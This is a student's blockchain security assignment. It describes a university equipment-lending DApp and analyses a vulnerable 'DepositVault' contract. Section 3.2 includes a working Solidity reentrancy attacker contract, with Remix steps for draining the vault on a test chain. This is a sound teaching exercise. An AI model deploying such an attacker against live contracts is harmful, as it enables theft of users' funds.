# University Equipment Lending DApp
## Blockchain Security Assignment

**Submitted by:** Muhammad Anas  
**Roll number:** 245360  
**Program:** BS Cyber Security  
**University:** Air University Aerospace & Aviation Campus, Kamra

---

# Question 1 — Equipment Lending DApp

## 1.1 Personal calculations

The last two digits of roll number 245360 are R = 60.

- Deposit = (R + 10) × 0.001 ETH = (60 + 10) × 0.001 = **0.07 ETH**
- Loan period = (R mod 5) + 3 = (60 mod 5) + 3 = **3 minutes**
- Penalty per started minute = 10% × 0.07 = **0.007 ETH**
- Maximum penalty = **0.07 ETH**

## 1.2 Application workflow

1. The admin connects a wallet and adds equipment.
2. A student connects a wallet and selects an available item.
3. The student pays exactly 0.07 ETH to borrow it.
4. The contract records the borrower and due timestamp.
5. The student requests the return after handing the equipment back.
6. The admin confirms the return.
7. The contract calculates the penalty and credits the student's refund balance.
8. The student withdraws their own refund. The admin can withdraw collected penalties only.

The penalty is calculated from the student's return-request timestamp compared with the due timestamp. This avoids charging the student for delay caused only by the admin's later confirmation.

## 1.3 Penalty example

Assume the return request is submitted five minutes after the due time.

- Deposit = 0.07 ETH
- Late penalty = 5 × 0.007 = 0.035 ETH
- Refund = 0.07 − 0.035 = **0.035 ETH**

The contract credits 0.035 ETH to the student's refund balance and 0.035 ETH to the collected-penalties balance.

## 1.4 Client request analysis

**Automatically loop through all borrowers and send refunds:** Rejected. A loop that transfers funds to every borrower can exceed the block gas limit. A failing recipient can also complicate batch processing. The safer withdrawal pattern lets each student withdraw their own credited refund.

**Store student names and CNIC on-chain:** Rejected. CNIC is sensitive personal information, and public blockchain records are difficult or impossible to erase. Store only the wallet address and necessary lending state on-chain. Keep identity information in a properly secured off-chain university database.

## 1.5 Security controls

- Admin-only equipment creation, name correction, return confirmation and penalty withdrawal.
- Exact deposit validation.
- Borrower identity check before a return request.
- Penalty capped at the deposit.
- Refund and penalty balances are set to zero before ETH transfers.
- Refunds are withdrawn by the relevant student.

---

# Question 2 — Frontend usability

The frontend has a wallet connection area, admin controls, equipment catalogue, student refund area and transaction status area.

| Criterion | Implementation |
|---|---|
| Clear layout and navigation | Separate panels with descriptive headings |
| Pending feedback | Displays wallet approval and transaction confirmation status |
| Success feedback | Displays successful transaction confirmation |
| Failure feedback | Displays readable wallet and contract errors |
| Payment confirmation | Shows wallet, chain ID and 0.07 ETH before requesting payment |
| Narrow-screen support | Responsive CSS layout and stacked mobile controls |
| Readable contrast | Light text on dark panels with distinct status colors |

The frontend uses MetaMask and ethers.js v6. The contract address must be inserted into `app.js` after deployment.

---

# Question 3 — DepositVault security analysis

## 3.1 Vulnerability table

| Vulnerability | Severity | Explanation |
|---|---|---|
| Reentrancy in `withdraw()` | Critical | External call occurs before deposit balance is reset |
| Unrestricted `setOwner()` | Critical | Any address can replace the owner |
| `tx.origin` authorization | High | Unsafe authentication through transaction origin |
| Timestamp-based randomness | High | Block timestamp is predictable/manipulable within limits |
| Ignored `send()` result | Medium | Failed reward transfer is not handled |
| Duplicate users | Medium | One address can be inserted repeatedly |
| Empty-array modulo | Medium | `users.length == 0` causes division-by-zero failure |
| Unbounded users array | Medium | Array growth can make future full-array operations expensive |
| Zero-value deposit | Low | Empty deposits are accepted |
| Missing events | Low | Important state changes lack event records |
| No zero-address check | Low | Owner can be set to the zero address |

## 3.2 Reentrancy attack demonstration

The original `withdraw()` sends ETH before setting `deposits[msg.sender]` to zero. A malicious receiver can call `withdraw()` again from its receive function before the first call finishes.

### Attack procedure in Remix

1. Compile and deploy the original `DepositVault`.
2. Fund the vault with ETH from a separate victim account using `deposit()`.
3. Deploy the `Attacker` contract with the vault address.
4. Call `attack()` on the attacker contract and send ETH.
5. Inspect the attacker and vault balances and transaction result.

Use the following attack contract:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract Attacker {
    IVault public vault;
    uint256 public attackAmount;

    constructor(address vaultAddress) {
        vault = IVault(vaultAddress);
    }

    function attack() external payable {
        require(msg.value > 0, "Send ETH");
        attackAmount = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= attackAmount) {
            vault.withdraw();
        }
    }
}
```

**Expected result:** The attacker's receive function re-enters the vulnerable vault while the recorded deposit is still nonzero. Repeated withdrawals can drain available vault funds, subject to available balance and gas.

**Evidence to attach:** Screenshots of the original vault deployment, victim funding transaction, attacker deployment, attack transaction and balances before/after. Run the demonstration on a local test chain with test ETH.

## 3.3 Fixed contract

The fixed `DepositVault` is included in the assignment solution. Its key changes are:

- Checks-effects-interactions in withdrawal.
- Owner-only access control.
- Zero-address validation.
- Positive deposit requirement.
- Duplicate-user prevention.
- Empty-user check before winner selection.
- Checked reward transfer.
- Events for important actions.

**Randomness limitation:** `block.prevrandao` is not suitable for high-value lotteries. A production reward system should use a verifiable randomness provider such as Chainlink VRF.

---

# Question 4 — Transaction and permanent data

## 4.1 Borrow transaction evidence

Deploy the equipment contract, add an item, connect a student wallet and borrow the item by paying 0.07 ETH.

Record the actual values from the transaction:

| Field | Evidence |
|---|---|
| Transaction hash | [Paste actual transaction hash] |
| Block number | [Paste actual block number] |
| Gas used | [Paste actual gas used] |
| Value | 0.07 ETH |
| Input data | [Paste actual input data] |
| Function | `borrowItem(uint256)` |
| Event | `ItemBorrowed` |

Do not invent transaction values. Use the successful transaction receipt and transaction details from Remix or the relevant block explorer.

## 4.2 Function selector

The function signature is:

`borrowItem(uint256)`

The selector is the first four bytes of the Keccak-256 hash of the function signature.

Verify it using ethers.js:

```javascript
const selector = ethers.id("borrowItem(uint256)").slice(0, 10);
console.log(selector);
```

The transaction input consists of the four-byte selector followed by the ABI-encoded item ID.

## 4.3 Event logs

The borrowing function emits `ItemBorrowed`, which records the item ID, student's wallet address and deposit amount. Inspect the transaction receipt logs to capture this evidence.

## 4.4 Correction of an incorrect item name

Assume the admin mistakenly stored `Raspberry Pi Kit 4`, while the correct name is `Raspberry Pi 5 Kit`.

The admin can call:

```solidity
updateItemName(0, "Raspberry Pi 5 Kit");
```

Then call `getItem(0)` to verify the corrected current name.

The current contract state can be updated, but the original transaction and original `ItemAdded` event remain in blockchain history. They cannot be erased or rewritten.

## 4.5 Benefit and risk of permanent records

**Benefit:** Transparency and auditability. The university can verify borrowing, return, deposit and penalty transactions.

**Risk:** Privacy. Sensitive information recorded on a public blockchain may remain accessible permanently. CNIC and student identity details should therefore remain off-chain.

---

# Conclusion

The University Equipment Lending DApp demonstrates how smart contracts can manage equipment borrowing, deposits, returns, penalties and refunds. It uses wallet-based access, transaction feedback and responsive frontend design. The security analysis identifies weaknesses in the provided vault contract and explains how safer access control and withdrawal patterns reduce risk.
